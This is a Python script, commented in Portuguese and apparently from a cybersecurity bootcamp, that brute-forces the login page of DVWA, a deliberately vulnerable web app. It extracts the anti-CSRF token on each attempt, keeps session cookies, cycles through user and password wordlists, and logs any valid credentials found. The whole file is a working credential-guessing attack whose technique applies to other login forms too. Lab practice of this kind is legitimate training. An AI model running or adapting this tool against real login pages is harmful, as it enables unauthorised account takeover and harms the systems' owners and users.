#!/usr/bin/env python3
"""
DVWA Login Brute-Force - ferramenta educacional de laboratorio
-----------------------------------------------------------------
Uso previsto: ambiente de laboratorio ISOLADO (rede host-only), contra uma
instancia PROPRIA do DVWA (Damn Vulnerable Web Application - www.dvwa.co.uk),
como parte de um desafio de bootcamp em ciberseguranca (treino de SOC/pentest).

O que faz:
  - Busca a pagina de login do DVWA e extrai o token anti-CSRF (user_token),
    que o DVWA muda a cada requisicao.
  - Mantem o cookie de sessao (PHPSESSID) por tentativa, como um navegador faria.
  - Tenta cada combinacao usuario/senha da wordlist e registra o resultado.

Requisitos:
  pip install requests --break-system-packages

Uso:
  python3 03_dvwa_bruteforce.py http://192.168.56.101/dvwa \
      -U ../wordlists/usuarios.txt -P ../wordlists/senhas.txt
"""

import argparse
import re
import sys
import time

import requests

USER_TOKEN_RE = re.compile(r"name=['\"]user_token['\"]\s+value=['\"]([a-f0-9]+)['\"]")


def get_login_token(session: requests.Session, base_url: str) -> str | None:
    """Busca login.php e extrai o user_token atual (CSRF), se existir."""
    resp = session.get(f"{base_url}/login.php", timeout=10)
    match = USER_TOKEN_RE.search(resp.text)
    return match.group(1) if match else None


def try_login(session: requests.Session, base_url: str, username: str, password: str):
    """Tenta um login. Retorna (sucesso: bool, resposta)."""
    token = get_login_token(session, base_url)

    data = {
        "username": username,
        "password": password,
        "Login": "Login",
    }
    if token:
        data["user_token"] = token

    resp = session.post(f"{base_url}/login.php", data=data, timeout=10, allow_redirects=True)

    # DVWA exibe "Login failed" na tela quando as credenciais estao erradas.
    failed = "Login failed" in resp.text
    return (not failed), resp


def load_wordlist(path: str) -> list[str]:
    with open(path, "r", encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip() and not line.startswith("#")]


def main() -> int:
    parser = argparse.ArgumentParser(description="Brute force educacional contra DVWA (login.php)")
    parser.add_argument("target", help="URL base do DVWA, ex: http://192.168.56.101/dvwa")
    parser.add_argument("-U", "--users", required=True, help="Arquivo de wordlist de usuarios")
    parser.add_argument("-P", "--passwords", required=True, help="Arquivo de wordlist de senhas")
    parser.add_argument("-d", "--delay", type=float, default=0.5, help="Atraso entre tentativas (s)")
    parser.add_argument("-o", "--output", default="resultados/dvwa-bruteforce.txt", help="Arquivo de log")
    args = parser.parse_args()

    users = load_wordlist(args.users)
    passwords = load_wordlist(args.passwords)

    print(f"[*] Alvo: {args.target}")
    print(f"[*] {len(users)} usuarios x {len(passwords)} senhas = {len(users) * len(passwords)} tentativas")

    found: list[tuple[str, str]] = []

    import os
    os.makedirs(os.path.dirname(args.output) or ".", exist_ok=True)

    with open(args.output, "w", encoding="utf-8") as log:
        log.write(f"DVWA Brute Force - {args.target}\n")
        log.write(f"Usuarios: {args.users} | Senhas: {args.passwords}\n\n")

        for user in users:
            session = requests.Session()  # sessao nova por usuario (cookie/token limpos)
            for pwd in passwords:
                try:
                    success, _resp = try_login(session, args.target, user, pwd)
                except requests.RequestException as exc:
                    line = f"[ERRO] {user}:{pwd} -> {exc}"
                    print(line)
                    log.write(line + "\n")
                    continue

                status = "SUCESSO" if success else "falhou"
                line = f"[{status}] {user}:{pwd}"
                print(line)
                log.write(line + "\n")

                if success:
                    found.append((user, pwd))
                    break  # achou a senha desse usuario; passa para o proximo usuario

                time.sleep(args.delay)

        log.write("\n--- RESUMO ---\n")
        if found:
            for user, pwd in found:
                log.write(f"Credenciais validas: {user}:{pwd}\n")
        else:
            log.write("Nenhuma credencial valida encontrada.\n")

    print("\n[*] Resultado:")
    if found:
        for user, pwd in found:
            print(f"  -> {user}:{pwd}")
    else:
        print("  Nenhuma credencial valida encontrada.")
    print(f"[*] Log completo salvo em: {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
